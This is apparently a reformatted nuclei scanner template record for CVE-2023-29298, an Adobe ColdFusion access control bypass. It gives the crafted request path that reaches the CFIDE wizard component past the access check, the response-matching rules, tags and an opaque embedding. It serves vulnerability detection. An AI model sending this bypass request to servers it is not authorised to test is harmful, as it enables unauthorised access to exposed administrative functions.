# Slot: fd86cd1c9ccbb92a
## Domain
security/nuclei/high

## Invariant
Adobe ColdFusion - Access Control Bypass

## Context
tags: cve2023, cve, adobe, auth-bypass, coldfusion, kev, vkev, vuln
cwe: CWE-284, NVD-CWE-Other
provenance: nuclei-templates/http/cves/2023/CVE-2023-29298.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}//CFIDE/wizards/common/utils.cfc?method=wizardHash&inPassword=foo&_cfclient=true&returnFormat=wddx']

## Gate
- regex part=body values=['([0-9a-fA-F]{32},){2}[0-9a-fA-F]{32}'] cond=or
- dsl part=body values=['contains(content_type, "text/html")', 'status_code == 200', 'len(trim_space(body)) == 106'] cond=and

## Embedding
7dTvCxD7DhLvCAMMDPUKB/gI8BsU/xL15hID4ATK8/IH9wT77gH1/xAB6O0I/QX7DvcPB/8f//EQ+AgIDg69Jv4KBeHyAwEC3gIVEA//C/P5Af8B8ggGBRcH/uQUBN35H//4fwL68PIc8wTyFu4R9xHpBwgEAv0JCgIT/AsIBif7AwUGCAX5C/0HGOsFHvoA/BHoEufiEifsCf0MDgkJCxPl9CYF4QkU6/vi6O/2DQH+CfQK3Pn3FAcCCggOA8716wgNCvjuE9gdDgf66w/88w385w4C9/T85hMO/w4I9Y0E8v7u8wvs7gIUDufwDAUR6/UQBwEJCP0cLe8h+wAXBukL9/gDDf79/vvzF+EADPr1A/v7DAj69wQBCxPt8eYEBgkDIfP9GA0GAhH7+fz0//jy9wAZ+AIN4u4D9eceDKwJEgIIAwDo2vDvEPYNAhMQAQj48/s5CfDr8gIJCOv5GAES/v4KCfjqDwPy8fEDCA36DvH5CCsGCO/z9gf+ExUI

## Metadata
- source: marked
- severity: high
